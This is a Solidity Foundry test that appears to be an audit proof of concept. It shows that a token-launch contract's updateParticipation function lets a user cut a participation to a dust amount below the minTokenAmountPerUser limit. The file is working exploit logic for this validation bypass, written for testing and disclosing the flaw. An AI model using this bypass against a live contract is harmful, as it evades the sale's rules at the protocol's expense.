// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_128_L00_r1 is ExhibitHarness {
    bytes32 constant GID = "ch72gsb320000udocl363eofy";
    bytes32 constant PID1 = "participation_1_attacker_aaa";
    bytes32 constant PID2 = "participation_2_attacker_bbb";
    bytes32 constant NEW_PID = "participation_new_attacker_ccc";

    function _participate(bytes32 pid, uint256 tokenAmount) internal {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(GID, address(currency), tokenAmount));
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        _attacker(user1);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Attacker creates two participations, each above min (500e18)
        _participate(PID1, 1000 * 10 ** 18);
        _participate(PID2, 1000 * 10 ** 18);

        LaunchGroupSettings memory s = launch.getLaunchGroupSettings(GID);

        // Attempt to update PID1 down to a dust amount (1 token) — should be forbidden
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            prevLaunchParticipationId: PID1,
            newLaunchParticipationId: NEW_PID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1, // dust, far below minTokenAmountPerUser
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(upd));
        vm.prank(user1);
        bool ok = _bypass(
            "update participation below minTokenAmountPerUser",
            address(launch),
            abi.encodeWithSelector(Launch.updateParticipation.selector, upd, sig)
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PID);
        assertLt(info.tokenAmount, s.minTokenAmountPerUser, "min not bypassed");
    }
}
